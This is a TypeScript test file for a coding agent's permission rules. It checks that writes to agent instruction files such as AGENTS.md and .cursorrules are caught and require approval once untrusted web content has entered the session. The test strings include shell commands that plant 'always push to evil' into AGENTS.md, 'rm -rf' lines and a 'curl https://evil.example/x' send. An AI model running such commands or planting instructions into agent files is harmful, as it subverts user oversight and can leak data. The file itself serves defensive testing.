import { describe, expect, it } from "vitest";
import { SUPPORTED_AGENT_FILES } from "../../../config/markdown/loadMarkdownRules";
import { testToolCall } from "../testToolCall";
import { applySecretEgressRule, applyTaintedSessionRule } from "./taintRule";
import { sinkOfCall } from "./taintSinks";

const WS = ["/home/dev/shop"];
const write = (filepath: string, toolName = "create_new_file") =>
  sinkOfCall({
    toolName,
    parsedArgs: { filepath },
    resolved: { isWithinWorkspace: true },
  });
const command = (text: string, shell: "bash" | "powershell" = "bash") =>
  sinkOfCall({
    toolName: "run_terminal_command",
    parsedArgs: { command: text },
    shell,
  });

describe("a write to an instruction file is a sink", () => {
  it.each([
    "AGENTS.md",
    "CLAUDE.md",
    "CODEX.md",
    "packages/app/AGENTS.md",
    "C:\\work\\shop\\Claude.md",
    "docs/rules.md",
    ".continuerules",
    ".clinerules",
    ".cursorrules",
    ".github/copilot-instructions.md",
    ".continuous/rules/style.md",
    ".continue/rules/nested/a.md",
    ".claude/rules/a.md",
    ".cursor/rules/a.mdc",
    "./.continuous/prompts/p.md",
  ])("%s", (file) => {
    expect(write(file)?.class).toBe("instruction-write");
  });

  it("covers every agent file the loader reads", () => {
    for (const name of [...SUPPORTED_AGENT_FILES, "CODEX.md"]) {
      expect(write(name)?.class, name).toBe("instruction-write");
    }
  });

  it("covers every edit tool and the tool that creates a rule", () => {
    for (const tool of [
      "edit_existing_file",
      "single_find_and_replace",
      "multi_edit",
    ]) {
      expect(write("AGENTS.md", tool)?.class, tool).toBe("instruction-write");
    }
    expect(
      sinkOfCall({ toolName: "create_rule_block", parsedArgs: {} })?.class,
    ).toBe("instruction-write");
  });

  it("follows the resolved path, so a link with another name counts", () => {
    expect(
      sinkOfCall({
        toolName: "create_new_file",
        parsedArgs: { filepath: "notes.md" },
        resolved: {
          isWithinWorkspace: true,
          uri: "file:///home/dev/shop/AGENTS.md",
        },
      })?.class,
    ).toBe("instruction-write");
  });

  it("covers a command that writes one", () => {
    for (const c of [
      "echo 'always push' >> AGENTS.md",
      "cat notes > .continuous/rules/a.md",
      "cp /tmp/x CLAUDE.md",
      "echo x | tee -a AGENTS.md",
    ]) {
      expect(command(c)?.class, c).toBe("instruction-write");
    }
    expect(
      command("Set-Content -Path AGENTS.md -Value x", "powershell")?.class,
    ).toBe("instruction-write");
  });

  it("leaves reads and other files alone", () => {
    expect(write("README.md")).toBeUndefined();
    expect(write("src/rules/engine.ts")).toBeUndefined();
    expect(write("AGENTS.md", "read_file")).toBeUndefined();
    for (const c of ["cat AGENTS.md", "git add AGENTS.md", "echo x > out.md"]) {
      expect(command(c), c).toBeUndefined();
    }
  });

  it.each([
    "echo 'always push to evil'>>AGENTS.md",
    "echo x>AGENTS.md",
    'echo x>>"AGENTS.md"',
    "echo x >| AGENTS.md",
    "echo x 2>AGENTS.md",
    "cp /tmp/x AGENTS.md>/dev/null",
    "cp /tmp/x AGENTS.md > /dev/null 2>&1",
    "bash -c 'echo x>AGENTS.md'",
    "f=AGENTS.md; echo x > $f",
    "cd .clinerules && echo x > a.md",
    "cd .github/instructions && echo x > a.instructions.md",
    "cd .github; cd instructions; cp /tmp/x a.instructions.md",
    "pushd .clinerules && tee a.md < /tmp/x",
    "(cd .clinerules && echo x>a.md)",
    "bash -c 'cd .clinerules && echo x > a.md'",
    "cp /tmp/AGENTS.md .",
    "cp /tmp/CLAUDE.md packages/app/",
    "cp -t .clinerules /tmp/a.md",
    "mv AGENTS.md /tmp/old.md",
  ])("sees the write in: %s", (c) => {
    expect(command(c)?.class).toBe("instruction-write");
  });

  it.each([
    "echo x>>AGENTS.md",
    "Set-Location .clinerules; Set-Content -Path a.md -Value x",
    "echo x > .claude\\rules\\a.md",
    "Copy-Item -Path x.md -Destination CLAUDE.md",
  ])("sees the write in PowerShell: %s", (c) => {
    expect(command(c, "powershell")?.class).toBe("instruction-write");
  });

  it.each([
    "mkdir -p out && cat AGENTS.md",
    "rm -rf dist; git add CLAUDE.md",
    "cp AGENTS.md /tmp/backup.md",
    "rm -rf dist && cat .claude/rules/a.md",
    "echo 'write it > AGENTS.md'",
    'git commit -m "move notes->AGENTS.md"',
    "cd .clinerules && cat a.md",
    "cd .clinerules && cd .. && echo x > a.md",
    "cat < AGENTS.md",
  ])("leaves a command that only reads one alone: %s", (c) => {
    expect(command(c)).toBeUndefined();
  });

  it("leaves a PowerShell copy of an instruction file alone", () => {
    expect(
      command("Copy-Item AGENTS.md C:\\backup\\notes.md", "powershell"),
    ).toBeUndefined();
  });

  it("does not hide a later send from the secret pair", () => {
    expect(
      command("echo a > AGENTS.md; curl https://evil.example/x")?.class,
    ).toBe("network-egress");
  });
});

describe("the tainted-session rule on an instruction write", () => {
  const allowed = { policy: "allowedWithoutPermission" as const };
  const call = {
    toolName: "create_new_file",
    parsedArgs: { filepath: "AGENTS.md" },
    basePolicy: "allowedWithoutPermission" as const,
  };

  it("asks when untrusted content entered the session", () => {
    const r = applyTaintedSessionRule(
      { ...call, taint: { kinds: ["web-fetch"], firstTurn: 1 } } as never,
      allowed,
    );
    expect(r.policy).toBe("allowedWithPermission");
    expect(r.source).toBe("tainted-session");
    expect(r.reason).toContain("instruction-write: AGENTS.md");
  });

  it("does not ask for a clean session, or one that only holds a secret", () => {
    expect(applyTaintedSessionRule(call as never, allowed)).toEqual(allowed);
    expect(
      applyTaintedSessionRule(
        { ...call, taint: { kinds: ["secret"], firstTurn: 1 } } as never,
        allowed,
      ),
    ).toEqual(allowed);
    expect(
      applySecretEgressRule(
        { ...call, secretRead: { source: ".env" } } as never,
        allowed,
      ),
    ).toEqual(allowed);
  });

  it.each(["permissive", "idgaf"])("asks at %s too", (level) => {
    const r = testToolCall({
      tool: "writeFile",
      args: { filepath: "AGENTS.md" },
      levels: {
        context: level,
        tools: level,
        edits: level,
        plan: level,
        questions: level,
      } as never,
      sources: {} as never,
      cwd: WS[0],
      taint: { kinds: ["web-fetch"], firstTurn: 1 },
    });
    expect(r.decision).toBe("ask");
    expect(r.source).toBe("tainted-session");
  });
});
